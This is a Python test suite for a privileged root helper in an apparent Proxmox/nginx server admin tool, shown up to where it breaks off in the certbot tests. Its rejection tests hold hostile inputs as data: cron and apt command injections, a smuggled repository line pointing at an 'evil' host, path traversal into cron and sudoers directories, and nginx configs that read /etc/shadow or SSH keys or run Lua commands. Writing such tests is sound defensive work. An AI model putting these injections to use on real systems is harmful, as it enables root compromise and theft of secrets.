#!/usr/bin/python3
"""Tests for helpers/root-helper.py.

    python3 tests/root-helper.test.py

Runs the helper against a temporary fake root (FLOPPYOPS_ROOT_HELPER_TEST_ROOT).
All tools are stub scripts that record their argv; nothing on the real system
is touched. Run as root to also check owner/group of written files.
"""

import importlib.machinery
import importlib.util
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.realpath(__file__)))
HELPER = os.path.join(REPO, 'helpers', 'root-helper.py')
IS_ROOT = os.geteuid() == 0

PASS = 0
FAIL = 0


def ok(cond, name, detail=''):
    global PASS, FAIL
    if cond:
        PASS += 1
        print('  ok    ' + name)
    else:
        FAIL += 1
        print('  FAIL  ' + name)
        if detail:
            for line in str(detail).splitlines()[:8]:
                print('        ' + line)


STUB = r'''#!/usr/bin/python3
import json, os, re, sys
root = os.environ.get('FLOPPYOPS_ROOT_HELPER_TEST_ROOT', '')
name = os.path.basename(sys.argv[0])
data = ''
if not sys.stdin.isatty():
    try:
        data = sys.stdin.read()
    except Exception:
        data = ''
extra = {}
for i, a in enumerate(sys.argv):
    if a == 'preshared-key' and i + 1 < len(sys.argv):
        try:
            extra['psk_file'] = open(sys.argv[i + 1]).read()
            extra['psk_mode'] = oct(os.stat(sys.argv[i + 1]).st_mode & 0o777)
        except OSError as e:
            extra['psk_file'] = 'ERR ' + str(e)
with open(os.path.join(root, 'calls.log'), 'a') as fh:
    fh.write(json.dumps({'argv': [name] + sys.argv[1:], 'env': {k: os.environ.get(k) for k in ('PATH', 'LC_ALL', 'DEBIAN_FRONTEND', 'SUDO_USER')}, **extra}) + '\n')
key = name + ('_' + sys.argv[1] if len(sys.argv) > 1 else '')
full = re.sub(r'[^A-Za-z0-9]', '_', '_'.join([name] + sys.argv[1:]))[:200]
for cand in (full, key, name):
    p = os.path.join(root, 'stub-out', cand)
    if os.path.exists(p):
        sys.stdout.write(open(p).read())
        break
rc = 0
for cand in (full, key, name):
    p = os.path.join(root, 'stub-rc', cand)
    if os.path.exists(p):
        rc = int(open(p).read().strip() or 0)
        break
sys.exit(rc)
'''

BINS = ['apt-get', 'certbot', 'fail2ban-client', 'iptables', 'journalctl', 'nginx', 'pct', 'pvesh',
        'sysctl', 'systemctl', 'systemd-run', 'wg', 'zfs', 'zpool']


class Root:
    def __init__(self):
        self.dir = tempfile.mkdtemp(prefix='floppyops-rh-test.')
        for d in ['bin', 'stub-out', 'stub-rc', 'etc/cron.d', 'etc/cron.daily', 'etc/cron.hourly',
                  'etc/apt/sources.list.d', 'etc/nginx/sites-available', 'etc/nginx/sites-enabled',
                  'etc/letsencrypt', 'etc/wireguard', 'etc/pve/lxc', 'etc/pve/qemu-server', 'etc/network',
                  'etc/floppyops-lite', 'etc/fail2ban/action.d', 'usr/local/sbin', 'var/log', 'var/log/nginx']:
            os.makedirs(self.p('/' + d), exist_ok=True)
        os.chmod(self.p('/var/log/nginx'), 0o755)
        for b in BINS:
            path = self.p('/bin/' + b)
            with open(path, 'w') as fh:
                fh.write(STUB)
            os.chmod(path, 0o755)

    def p(self, path):
        return self.dir + path

    def write(self, path, content, mode=0o644):
        full = self.p(path)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, 'w') as fh:
            fh.write(content)
        os.chmod(full, mode)

    def read(self, path):
        with open(self.p(path)) as fh:
            return fh.read()

    def exists(self, path):
        return os.path.lexists(self.p(path))

    def stub(self, key, out=None, rc=None):
        if out is not None:
            with open(self.p('/stub-out/' + key), 'w') as fh:
                fh.write(out)
        if rc is not None:
            with open(self.p('/stub-rc/' + key), 'w') as fh:
                fh.write(str(rc))

    def stub_argv(self, argv, out=None, rc=None):
        """Stub output for one exact call (tool name + arguments)."""
        self.stub(re.sub(r'[^A-Za-z0-9]', '_', '_'.join(argv))[:200], out, rc)

    def zfs_mp(self, ds, mp):
        self.stub_argv(['zfs', 'get', '-H', '-o', 'value', 'mountpoint', ds], out=mp + '\n')

    def clear_stubs(self):
        for d in ('stub-out', 'stub-rc'):
            for f in os.listdir(self.p('/' + d)):
                os.unlink(self.p('/' + d + '/' + f))

    def calls(self):
        path = self.p('/calls.log')
        if not os.path.exists(path):
            return []
        with open(path) as fh:
            out = [json.loads(l) for l in fh if l.strip()]
        os.unlink(path)
        return out

    def cleanup(self):
        shutil.rmtree(self.dir, ignore_errors=True)


R = None


def h(*args, stdin=None, env=None):
    e = {'PATH': '/usr/bin:/bin', 'FLOPPYOPS_ROOT_HELPER_TEST_ROOT': R.dir}
    if env:
        e.update(env)
    proc = subprocess.run([sys.executable, '-I', HELPER] + list(args), input=(stdin or '').encode('utf-8', 'surrogateescape'),
                          stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=e)
    return proc.returncode, proc.stdout.decode(), proc.stderr.decode()


def rejected(name, *args, stdin=None, expect=None):
    """Refused with exit 2; at most read-only lookups (zfs get) ran before."""
    R.calls()
    rc, out, err = h(*args, stdin=stdin)
    calls = [c for c in R.calls() if c['argv'][:2] != ['zfs', 'get']]
    good = rc == 2 and 'root-helper:' in err and not calls
    if expect is not None:
        good = good and expect in err
    ok(good, 'abgelehnt: ' + name, 'rc=%s err=%s calls=%s' % (rc, err.strip(), calls))


def argv_of(calls):
    return [c['argv'] for c in calls]


def mode_of(path):
    return stat.S_IMODE(os.lstat(R.p(path)).st_mode)


def owner_of(path):
    st = os.lstat(R.p(path))
    return st.st_uid, st.st_gid


def load_module():
    loader = importlib.machinery.SourceFileLoader('root_helper', HELPER)
    spec = importlib.util.spec_from_loader('root_helper', loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


# ══════════════════════════════════════════════════════════
def t_general():
    print('Allgemein')
    rejected('unbekanntes Verb', 'rm-rf', '/')
    rejected('ohne Verb')  # no args at all
    rejected('Steuerzeichen im Argument', 'nginx-site-read', 'a\nb')
    rejected('Tab im Argument', 'f2b-status', 'ss\thd')
    rejected('zu langes Argument', 'f2b-status', 'a' * 5000)
    rejected('falsche Anzahl', 'nginx-test', 'extra')
    # Test override ignored when started through sudo.
    R.write('/etc/nginx/sites-available/rh-probe-site', 'server {}\n')
    rc, out, _ = h('nginx-site-read', 'rh-probe-site')
    ok(rc == 0 and out == 'server {}\n', 'Test-Root wirkt ohne sudo')
    rc, out, err = h('nginx-site-read', 'rh-probe-site', env={'SUDO_USER': 'www-data'})
    ok(rc == 1 and out == '', 'Test-Root wird mit SUDO_USER ignoriert', err)
    rc, out, err = h('nginx-site-read', 'rh-probe-site', env={'SUDO_COMMAND': '/x'})
    ok(rc == 1, 'Test-Root wird mit SUDO_COMMAND ignoriert', err)
    os.unlink(R.p('/etc/nginx/sites-available/rh-probe-site'))
    rejected('stdin zu groß', 'nginx-site-write', 'big', stdin='#' * (1024 * 1024 + 10), expect='zu groß')


def t_cron():
    print('Cron')
    R.write('/usr/local/sbin/floppyops-lite-update', '#!/bin/sh\n', 0o755)
    R.write('/etc/cron.daily/floppyops-lite-app-update', 'old\n')
    rc, out, err = h('cron-set', 'app', '4', '0')
    content = R.read('/etc/cron.d/floppyops-lite-app-update') if rc == 0 else ''
    ok(rc == 0 and content == '# FloppyOps Lite App Auto-Update (signed releases only)\n'
       '0 4 * * * root /usr/local/sbin/floppyops-lite-update --cron > /var/log/floppyops-lite-app-update.log 2>&1\n',
       'cron-set app: exakte Zeile', content + err)
    ok(rc == 0 and mode_of('/etc/cron.d/floppyops-lite-app-update') == 0o644, 'cron-set app: Modus 0644')
    if IS_ROOT:
        ok(owner_of('/etc/cron.d/floppyops-lite-app-update') == (0, 0), 'cron-set app: root:root')
    ok(not R.exists('/etc/cron.daily/floppyops-lite-app-update'), 'cron-set app: altes cron.daily entfernt')
    rc, out, err = h('cron-set', 'system', '23', '7')
    content = R.read('/etc/cron.d/floppyops-lite-update') if rc == 0 else ''
    ok(content == '# FloppyOps Lite Auto-Update\n0 23 * * 7 root ( apt-get update -qq && '
       'DEBIAN_FRONTEND=noninteractive apt-get dist-upgrade -y -qq -o Dpkg::Options::=--force-confdef '
       '-o Dpkg::Options::=--force-confold && apt-get autoremove -y -qq ) > '
       '/var/log/floppyops-lite-update.log 2>&1\n', 'cron-set system: exakte Zeile, ganze Kette im Log', content + err)
    rc, _, _ = h('cron-remove', 'system')
    ok(rc == 0 and not R.exists('/etc/cron.d/floppyops-lite-update'), 'cron-remove system')
    rejected('Stunde 24', 'cron-set', 'app', '24', '0')
    rejected('Wochentag 8', 'cron-set', 'app', '4', '8')
    rejected('negative Stunde', 'cron-set', 'app', '-1', '0')
    rejected('Stunde mit Leerzeichen/Befehl', 'cron-set', 'app', '4 root id', '0')
    rejected('fremde Cron-Art', 'cron-set', '../../etc/cron.d/x', '1', '1')
    rejected('Dateipfad als Art', 'cron-remove', '/etc/cron.d/evil')
    os.unlink(R.p('/usr/local/sbin/floppyops-lite-update'))
    rejected('app ohne Updater', 'cron-set', 'app', '4', '0', expect='Updater')


def t_apt():
    print('apt')
    R.calls()
    rc, _, _ = h('apt-update', 'quiet')
    calls = R.calls()
    ok(rc == 0 and argv_of(calls) == [['apt-get', 'update', '-qq']], 'apt-update quiet', calls)
    ok(calls and calls[0]['env']['LC_ALL'] == 'C' and calls[0]['env']['PATH'] == '/usr/sbin:/usr/bin:/sbin:/bin',
       'saubere Umgebung (PATH, LC_ALL)', calls)
    KEEP = ['-o', 'Dpkg::Options::=--force-confdef', '-o', 'Dpkg::Options::=--force-confold']
    STATE = '/var/lib/floppyops-lite/apt-upgrade.json'
    os.makedirs(R.p('/var/log'), exist_ok=True)
    rc, _, err = h('apt-upgrade-run')
    calls = [c for c in R.calls() if c['argv'][0] == 'apt-get']
    ok(rc == 0 and argv_of(calls) == [['apt-get', 'dist-upgrade', '-y'] + KEEP, ['apt-get', 'autoremove', '-y']],
       'apt-upgrade-run: feste Argumente, geänderte Konfig bleibt', [calls, err])
    ok(calls and calls[0]['env']['DEBIAN_FRONTEND'] == 'noninteractive', 'apt-upgrade-run: noninteractive')
    state = json.loads(R.read(STATE)) if R.exists(STATE) else {}
    ok(state.get('running') is False and state.get('ok') is True and mode_of(STATE) == 0o644, 'apt-upgrade-run: Status fertig, lesbar', state)
    R.stub('apt-get', rc=100)
    rc, _, _ = h('apt-upgrade-run')
    state = json.loads(R.read(STATE))
    ok(rc == 100 and state['ok'] is False and 'dist-upgrade' in state['output'], 'apt-upgrade-run: Fehler im Status', state)
    ok(len([c for c in R.calls() if c['argv'][0] == 'apt-get']) == 1, 'apt-upgrade-run: nach Fehler kein autoremove')
    R.clear_stubs()
    R.stub('systemctl', out='inactive\n', rc=3)
    rc, out, err = h('apt-upgrade-start')
    calls = [c['argv'] for c in R.calls()]
    runs = [c for c in calls if c[0] == 'systemd-run']
    ok(rc == 0 and json.loads(out)['started'] is True and len(runs) == 1 and runs[0][1:3] == ['--unit', 'floppyops-lite-apt-upgrade']
       and runs[0][-1] == 'apt-upgrade-run' and not [c for c in calls if c[0] == 'apt-get'],
       'apt-upgrade-start: eigene systemd-Unit', [calls, err])
    ok(json.loads(R.read(STATE))['running'] is True, 'apt-upgrade-start: Status läuft')
    R.stub('systemd-run', out='kaputt', rc=1)
    rc, _, err = h('apt-upgrade-start')
    ok(rc == 2 and 'kaputt' in err and json.loads(R.read(STATE))['running'] is False, 'apt-upgrade-start: Startfehler gemeldet', err)
    R.stub('systemctl', out='active\n')
    R.calls()
    rc, out, _ = h('apt-upgrade-start')
    ok(rc == 0 and json.loads(out)['started'] is False and not [c for c in R.calls() if c['argv'][0] == 'systemd-run'],
       'apt-upgrade-start: kein zweiter Lauf')
    R.clear_stubs()
    R.calls()
    h('apt-install', 'certbot-nginx')
    ok(argv_of(R.calls()) == [['apt-get', 'install', '-y', 'certbot', 'python3-certbot-nginx']], 'apt-install certbot-nginx')
    rejected('apt-update mit -o', 'apt-update', '-o')
    rejected('apt-upgrade-run mit Option', 'apt-upgrade-run', '-o', 'DPkg::Pre-Invoke=id')
    rejected('beliebiges Paket', 'apt-install', 'netcat')
    # repos
    R.write('/etc/apt/sources.list.d/pve-enterprise.list', 'deb https://enterprise.proxmox.com/debian/pve bookworm pve-enterprise\n')
    rc, _, err = h('apt-repo-toggle', 'pve-enterprise.list', 'off')
    ok(rc == 0 and R.read('/etc/apt/sources.list.d/pve-enterprise.list').startswith('# deb https://enterprise'), 'apt-repo-toggle .list off', err)
    h('apt-repo-toggle', 'pve-enterprise.list', 'on')
    ok(R.read('/etc/apt/sources.list.d/pve-enterprise.list').startswith('deb https://enterprise'), 'apt-repo-toggle .list on')
    R.write('/etc/apt/sources.list.d/mixed.list', '# Proxmox enterprise\n#deb https://a.example/ x main\n# deb-src https://a.example/ x main\n'
            '#  Hinweis: nicht aktivieren\n#Types: deb\n')
    rc, _, err = h('apt-repo-toggle', 'mixed.list', 'on')
    ok(rc == 0 and R.read('/etc/apt/sources.list.d/mixed.list') == '# Proxmox enterprise\ndeb https://a.example/ x main\n'
       'deb-src https://a.example/ x main\n#  Hinweis: nicht aktivieren\n#Types: deb\n',
       'apt-repo-toggle on: nur deb/deb-src-Zeilen, andere Kommentare bleiben', R.read('/etc/apt/sources.list.d/mixed.list') + err)
    h('apt-repo-toggle', 'mixed.list', 'off')
    h('apt-repo-toggle', 'mixed.list', 'on')
    ok(R.read('/etc/apt/sources.list.d/mixed.list').count('\ndeb') == 2, 'apt-repo-toggle off/on wieder hergestellt')
    R.write('/etc/apt/sources.list.d/pve-enterprise.sources', 'Types: deb\nURIs: https://enterprise.proxmox.com/debian/pve\nSuites: trixie\nComponents: pve-enterprise\n')
    h('apt-repo-toggle', 'pve-enterprise.sources', 'off')
    ok(R.read('/etc/apt/sources.list.d/pve-enterprise.sources').startswith('Enabled: no\nTypes: deb\n'), 'apt-repo-toggle .sources off')
    rc, out, _ = h('apt-repo-create', 'pve-no-subscription', 'bookworm')
    ok(rc == 0 and R.read('/etc/apt/sources.list.d/pve-no-subscription.list') == 'deb http://download.proxmox.com/debian/pve bookworm pve-no-subscription\n', 'apt-repo-create (.list)')
    rc, out, _ = h('apt-repo-create', 'pve-enterprise', 'trixie')
    ok(rc == 0 and 'Components: pve-enterprise' in R.read('/etc/apt/sources.list.d/pve-enterprise.sources'), 'apt-repo-create (deb822)')
    rc, _, _ = h('apt-repo-nosub', 'trixie')
    ok(rc == 0 and 'Components: pve-no-subscription' in R.read('/etc/apt/sources.list.d/proxmox.sources'), 'apt-repo-nosub trixie')
    R.write('/etc/apt/sources.list.d/ceph.sources', 'Types: deb\nURIs: https://enterprise.proxmox.com/debian/ceph-squid\nSuites: trixie\nComponents: enterprise\n')
    rc, _, err = h('apt-repo-ceph-nosub', 'ceph.sources', 'trixie')
    ok(rc == 0 and 'URIs: http://download.proxmox.com/debian/ceph-squid\n' in R.read('/etc/apt/sources.list.d/ceph.sources'), 'apt-repo-ceph-nosub', err)
    odd = '# enterprise.proxmox.com/debian/ceph-squid\nTypes: deb\nURIs: https://a.example/x https://enterprise.proxmox.com/debian/ceph-squid\nSuites: trixie\n'
    R.write('/etc/apt/sources.list.d/ceph2.sources', odd)
    rejected('apt-repo-ceph-nosub ohne erkennbaren Ceph-Namen', 'apt-repo-ceph-nosub', 'ceph2.sources', 'trixie')
    ok(R.read('/etc/apt/sources.list.d/ceph2.sources') == odd, 'apt-repo-ceph-nosub: Datei bleibt bei unklarem Namen unverändert')
    rejected('Repo-Datei mit ../', 'apt-repo-toggle', '../../sudoers.d/x.list', 'on')
    rejected('Repo-Datei mit /', 'apt-repo-toggle', 'a/b.list', 'on')
    rejected('Repo-Datei ohne .list/.sources', 'apt-repo-toggle', 'pve-enterprise.sh', 'on')
    rejected('fremde Komponente', 'apt-repo-create', 'main contrib', 'bookworm')
    rejected('Codename mit Leerzeichen', 'apt-repo-create', 'pve-enterprise', 'bookworm main')
    rejected('Codename mit Zeilenumbruch', 'apt-repo-nosub', 'trixie\ndeb http://evil/ x y')


def t_nginx():
    print('nginx')
    R.write('/etc/floppyops-lite/install-dir', '/opt/lite\n')
    site = 'server {\n    listen 80;\n    server_name example.com;\n    location / { proxy_pass http://10.0.0.5:80; }\n}\n'
    rc, out, err = h('nginx-site-write', 'example.com', stdin=site)
    ok(rc == 0 and R.read('/etc/nginx/sites-available/example.com') == site, 'nginx-site-write neue Site', err)
    ok(mode_of('/etc/nginx/sites-available/example.com') == 0o644, 'nginx-site-write Modus 0644')
    if IS_ROOT:
        ok(owner_of('/etc/nginx/sites-available/example.com') == (0, 0), 'nginx-site-write root:root')
    rc, _, _ = h('nginx-site-enable', 'example.com')
    link = R.p('/etc/nginx/sites-enabled/example.com')
    ok(rc == 0 and os.path.islink(link) and os.readlink(link) == R.p('/etc/nginx/sites-available/example.com'), 'nginx-site-enable Symlink')
    certbot_site = ('server {\n    listen 443 ssl;\n    server_name example.com;\n'
                    '    ssl_certificate /etc/letsencrypt/live/example.com/fullchain.pem;\n'
                    '    ssl_certificate_key /etc/letsencrypt/live/example.com/privkey.pem;\n'
                    '    include /etc/letsencrypt/options-ssl-nginx.conf;\n'
                    '    access_log /var/log/nginx/example.access.log combined buffer=32k;\n'
                    '    error_log /var/log/nginx/example.error.log warn;\n'
                    '    location / { proxy_pass http://10.0.0.5; }\n}\n')
    rc, _, err = h('nginx-site-write', 'example.com', stdin=certbot_site)
    ok(rc == 0, 'nginx-site-write mit SSL/Logs/include erlaubt', err)
    bad = {
        'load_module': 'load_module /tmp/x.so;\n',
        'error_log nach /etc': 'server { error_log /etc/cron.d/x; }\n',
        'access_log mit ../': 'server { access_log /var/log/nginx/../../../etc/cron.d/x; }\n',
        'access_log Format-Parameter': 'server { access_log /var/log/nginx/a.log evilfmt; }\n',
        'include beliebig': 'server { include /etc/shadow; }\n',
        'include Glob': 'server { include /etc/nginx/snippets/*.conf; }\n',
        'log_format': 'log_format x "$request";\n',
        'lua': 'server { content_by_lua_block { os.execute("id") } }\n',
        'client_body_temp_path': 'server { client_body_temp_path /root; }\n',
        'ssl_certificate engine:': 'server { ssl_certificate_key engine:pkcs11:x; }\n',
        'unbalancierte Quotes': 'server { return 200 "x; }\n',
        'NUL-Byte': 'server {}\0\n',
        'listen unix:': 'server { listen unix:/etc/cron.d/x; }\n',
        'listen unix: mit Flag': 'server { listen unix:/run/x.sock ssl; }\n',
        'listen Hostname/Pfad': 'server { listen /tmp/x; }\n',
        'listen fremdes Flag': 'server { listen 80 accept_filter=x; }\n',
        'listen Port 70000': 'server { listen 70000; }\n',
        'ssl_certificate /etc/shadow': 'server { ssl_certificate /etc/shadow; }\n',
        'ssl_certificate_key mit ..': 'server { ssl_certificate_key /etc/letsencrypt/../shadow; }\n',
        'ssl_dhparam fremd': 'server { ssl_dhparam /root/dh.pem; }\n',
        'ssl_password_file fremd': 'server { ssl_password_file /etc/pve/priv/authkey.key; }\n',
        'proxy_ssl_certificate_key fremd': 'server { proxy_ssl_certificate_key /root/.ssh/id_rsa; }\n',
        'ssl_certificate data:': 'server { ssl_certificate data:$x; }\n',
        'ssl_session_ticket_key fremd': 'server { ssl_session_ticket_key /var/www/k; }\n',
        'xslt_stylesheet': 'server { location / { xslt_stylesheet /etc/x.xslt; } }\n',
        'geoip_country': 'geoip_country /etc/shadow;\n',
        'geoip2': 'geoip2 /etc/x.mmdb { $x default=y; }\n',
        'modsecurity_rules_file': 'server { modsecurity_rules_file /etc/x; }\n',
        'passenger_root': 'server { passenger_root /tmp; }\n',
        'root ins Panel': 'server { root /var/www/server-admin; }\n',
        'root ins Panel (Unterordner)': 'server { root /var/www/server-admin/data; }\n',
        'root ins Panel mit ..': 'server { root /srv/../var/www/server-admin/; }\n',
        'alias ins Panel': 'server { location /x/ { alias /var/www/server-admin/; } }\n',
        'root mit Variable vor dem Panel-Pfad': 'server { root /var/www/$host; }\n',
        'root ins install-dir': 'server { root /opt/lite; }\n',
    }
    for name, content in bad.items():
        before = R.read('/etc/nginx/sites-available/example.com')
        rejected('nginx: ' + name, 'nginx-site-write', 'example.com', stdin=content)
        ok(R.read('/etc/nginx/sites-available/example.com') == before, 'nginx: Datei unverändert nach ' + name)
    good = {
        'listen-Varianten': 'server { listen 80; listen [::]:80; listen 443 ssl; listen [::]:443 ssl; '
                            'listen 127.0.0.1:8080 default_server; listen *:8443 ssl reuseport backlog=511; '
                            'listen [2001:db8::1]:443 quic ipv6only=on; listen 10.0.0.1; }\n',
        'PVE-Zertifikat (setup.sh)': 'server { listen 8443 ssl; ssl_certificate /etc/pve/local/pve-ssl.pem; '
                                     'ssl_certificate_key /etc/pve/local/pve-ssl.key; }\n',
        'certbot dhparam/options': 'server { ssl_dhparam /etc/letsencrypt/ssl-dhparams.pem; '
                                   'include /etc/letsencrypt/options-ssl-nginx.conf; }\n',
        '/etc/ssl und /etc/nginx/ssl': 'server { ssl_certificate /etc/ssl/certs/ssl-cert-snakeoil.pem; '
                                       'ssl_certificate_key /etc/nginx/ssl/site.key; ssl_trusted_certificate /etc/ssl/certs/ca.pem; }\n',
        'root/alias ausserhalb': 'server { root /var/www/html; location /s/ { alias /srv/static/; } }\n',
        'root ähnlich Panel-Name': 'server { root /var/www/server-admin2; }\n',
    }
    for name, content in good.items():
        rc, _, err = h('nginx-site-write', 'example.com', stdin=content)
        ok(rc == 0, 'nginx erlaubt: ' + name, err)
    # log directory must be root-only before log paths are accepted
    os.chmod(R.p('/var/log/nginx'), 0o777)
    rejected('access_log bei beschreibbarem /var/log/nginx', 'nginx-site-write', 'example.com',
             stdin='server { access_log /var/log/nginx/a.log; }\n', expect='/var/log/nginx muss root')
    os.chmod(R.p('/var/log/nginx'), 0o755)
    os.rename(R.p('/var/log/nginx'), R.p('/var/log/nginx.real'))
    os.symlink(R.p('/var/log/nginx.real'), R.p('/var/log/nginx'))
    rejected('error_log bei /var/log/nginx als Symlink', 'nginx-site-write', 'example.com',
             stdin='server { error_log /var/log/nginx/e.log; }\n')
    os.unlink(R.p('/var/log/nginx'))
    os.rename(R.p('/var/log/nginx.real'), R.p('/var/log/nginx'))
    rc, _, err = h('nginx-site-write', 'example.com', stdin='server { access_log off; error_log /var/log/nginx/e.log; }\n')
    ok(rc == 0, 'nginx: Logs bei root-eigenem /var/log/nginx erlaubt', err)
    # symlinked certificate directory leading elsewhere
    os.makedirs(R.p('/etc/ssl'), exist_ok=True)
    os.symlink('/etc', R.p('/etc/ssl/evil'))
    rejected('ssl_certificate über Symlink aus /etc/ssl heraus', 'nginx-site-write', 'example.com',
             stdin='server { ssl_certificate_key /etc/ssl/evil/shadow; }\n')
    os.unlink(R.p('/etc/ssl/evil'))
    rejected('Site-Name mit ../', 'nginx-site-write', '../sites-enabled/x', stdin='server {}\n')
    rejected('Site-Name mit /', 'nginx-site-write', 'a/b', stdin='server {}\n')
    rejected('Site-Name ..', 'nginx-site-delete', '..')
    rejected('Site-Name mit führendem -', 'nginx-site-write', '-x', stdin='server {}\n')
    # panel vhost protection
    R.write('/etc/nginx/sites-available/panel', 'server {\n    root /var/www/server-admin;\n    include snippets/floppyops-lite-deny.conf;\n}\n')
    rejected('Panel-vHost überschreiben', 'nginx-site-write', 'panel', stdin='server {}\n', expect='Panel')
    rejected('Panel-vHost (Name server-admin)', 'nginx-site-write', 'server-admin', stdin='server {}\n')
    rejected('Panel-vHost löschen', 'nginx-site-delete', 'panel')
    R.write('/etc/nginx/sites-available/custom-root', 'server {\n    root /opt/lite;\n}\n')
    rejected('Panel-vHost (install-dir als root)', 'nginx-site-write', 'custom-root', stdin='server {}\n')
    # symlink target protection
    os.symlink('/etc/shadow', R.p('/etc/nginx/sites-available/evil-link'))
    rejected('Ziel ist Symlink', 'nginx-site-write', 'evil-link', stdin='server {}\n')
    os.symlink('/etc/shadow', R.p('/etc/nginx/sites-enabled/shadow'))
    rc, out, _ = h('nginx-site-read', 'shadow')
    ok(rc == 1 and out == '', 'nginx-site-read folgt keinem Symlink aus sites-available heraus')
    R.write('/opt/other/site.conf', 'server {}\n')
    os.symlink(R.p('/opt/other/site.conf'), R.p('/etc/nginx/sites-enabled/outside'))
    rejected('sites-enabled-Symlink nach außen (kein stiller Neuanlage-Pfad)', 'nginx-site-write', 'outside',
             stdin='server {\n    listen 80;\n}\n', expect='Symlink')
    ok(not R.exists('/etc/nginx/sites-available/outside'), 'sites-enabled-Symlink nach außen: keine neue Datei in sites-available')
    # dangling link to sites-available/NAME (file deleted by hand): writing repairs it
    os.symlink('../sites-available/repair', R.p('/etc/nginx/sites-enabled/repair'))
    rc, out, err = h('nginx-site-write', 'repair', stdin='server {\n    listen 80;\n}\n')
    ok(rc == 0 and R.exists('/etc/nginx/sites-available/repair') and os.path.exists(R.p('/etc/nginx/sites-enabled/repair')),
       'hängender Symlink auf sites-available/NAME: Schreiben repariert ihn', out + err)
    # test / reload
    R.stub('nginx', out='nginx: the configuration file /etc/nginx/nginx.conf syntax is ok\n'
           'nginx: configuration file /etc/nginx/nginx.conf test is successful\n')
    R.calls()
    rc, out, _ = h('nginx-test')
    h('nginx-reload')
    h('nginx-start')
    ok(rc == 0 and 'successful' in out and argv_of(R.calls()) == [['nginx', '-t'], ['systemctl', 'reload', 'nginx'], ['systemctl', 'start', 'nginx']],
       'nginx-test / reload / start')
    # delete
    rc, out, _ = h('nginx-site-delete', 'example.com')
    ok(rc == 0 and json.loads(out)['remaining'] == [] and not R.exists('/etc/nginx/sites-available/example.com')
       and not R.exists('/etc/nginx/sites-enabled/example.com'), 'nginx-site-delete entfernt beide Dateien')
    # panel public toggle
    panel = ('server {\n    listen 443 ssl;\n    server_name panel.example.com;\n    root /var/www/server-admin;\n'
             '    index index.php;\n\n    allow 127.0.0.1;\n    allow 10.10.20.0/24;\n    deny all;\n\n'
             '    location / { try_files $uri /index.php; }\n}\n')
    R.write('/etc/nginx/sites-available/server-admin-ssl', panel)
    os.symlink(R.p('/etc/nginx/sites-available/server-admin-ssl'), R.p('/etc/nginx/sites-enabled/server-admin-ssl'))
    rc, out, err = h('panel-public', 'on')
    new = R.read('/etc/nginx/sites-available/server-admin-ssl')
    ok(rc == 0 and 'deny all' not in new and json.loads(out)['changed'], 'panel-public on entfernt allow/deny', out + err)
    rc, out, err = h('panel-public', 'off', '203.0.113.9')
    j = json.loads(out)
    ok(rc == 1 and j['need_list'] and j['suggest'] == ['127.0.0.1/32', '10.10.20.0/24', '203.0.113.9']
       and 'deny all' not in R.read('/etc/nginx/sites-available/server-admin-ssl'), 'panel-public off: sperrt den Admin nicht aus', out + err)
    rc, out, err = h('panel-public', 'off', '10.10.20.7')
    ok(rc == 0 and R.read('/etc/nginx/sites-available/server-admin-ssl') == panel, 'panel-public off: gemerkte Liste kommt genau zurück', out + err)
    h('panel-public', 'on')
    os.unlink(R.p('/etc/floppyops-lite/panel-whitelist'))
    rc, out, _ = h('panel-public', 'off', '203.0.113.9')
    ok(rc == 1 and json.loads(out)['suggest'] == ['203.0.113.9'], 'panel-public off: ohne Liste abgelehnt', out)
    rejected('panel-public off mit 0.0.0.0/0', 'panel-public', 'off', '203.0.113.9', '0.0.0.0/0')
    rejected('panel-public off mit nginx-Text', 'panel-public', 'off', '203.0.113.9', '203.0.113.9;}')
    rejected('panel-public off ohne Aufrufer', 'panel-public', 'off')
    inner = panel.replace('    location ', '    location /status {\n        allow 127.0.0.1;\n        deny all;\n    }\n    location ', 1)
    R.write('/etc/nginx/sites-available/server-admin-ssl', inner)
    rc, out, _ = h('panel-public', 'on')
    new = R.read('/etc/nginx/sites-available/server-admin-ssl')
    ok(rc == 0 and inner != panel and new.count('deny all;') == 1 and 'location /status {\n        allow 127.0.0.1;\n        deny all;' in new,
       'panel-public on: Schutz einzelner Pfade bleibt', new)
    two = panel.replace('    allow 127.0.0.1;\n    allow 10.10.20.0/24;\n    deny all;\n\n', '')
    R.write('/etc/nginx/sites-available/server-admin-ssl', two + '\n' + two)
    rc, out, _ = h('panel-public', 'off', '203.0.113.9', '203.0.113.0/24', '2001:db8::/32')
    new = R.read('/etc/nginx/sites-available/server-admin-ssl')
    ok(rc == 0 and new.count('    allow 2001:db8::/32;\n    deny all;\n') == 2, 'panel-public off: jeder server-Block gesperrt', new)
    R.stub('nginx', out='nginx: [emerg] broken\n', rc=1)
    before = R.read('/etc/nginx/sites-available/server-admin-ssl')
    rc, out, _ = h('panel-public', 'on')
    ok(rc == 1 and R.read('/etc/nginx/sites-available/server-admin-ssl') == before, 'panel-public: Rücknahme bei nginx -t-Fehler')
    R.clear_stubs()
    rejected('panel-public mit fremdem Wert', 'panel-public', 'maybe')


def t_certbot():
    print('certbot')
    R.calls()
    rc, _, err = h('certbot-certonly', 'nginx', 'example.com', 'keep', 'example.com', 'www.example.com')
    ok(rc == 0 and argv_of(R.calls()) == [['certbot', 'certonly', '--nginx', '--cert-name', 'example.com', '-d', 'example.com',
                                          '-d', 'www.example.com', '--non-interactive', '--agree-tos',
                                          '--register-unsafely-without-email', '--keep-until-expiring']], 'certonly nginx', err)
    rc, _, err = h('certbot-certonly', 'dns', 'example.com', 'force', 'example.com', '*.example.com')
    calls = argv_of(R.calls())
    ok(rc == 0 and calls and calls[0][:7] == ['certbot', 'certonly', '--dns-cloudflare', '--dns-cloudflare-credentials',
                                            R.p('/etc/letsencrypt/cloudflare-example.com.ini'),
                                            '--dns-cloudflare-propagation-seconds', '30']
       and '*.example.com' in calls[0] and calls[0][-1] == '--force-renewal', 'certonly dns-cloudflare mit Wildcard', calls)
    h('certbot-renew', 'example.com', 'force')
    h('certbot-nginx', 'example.com')
    h('certbot-delete', 'old.example.com-0001')
    h('certbot-certificates', 'example.com')
    h('certbot-plugins')
    ok(argv_of(R.calls()) == [
        ['certbot', 'renew', '--cert-name', 'example.com', '--force-renewal', '--no-random-sleep-on-renew'],
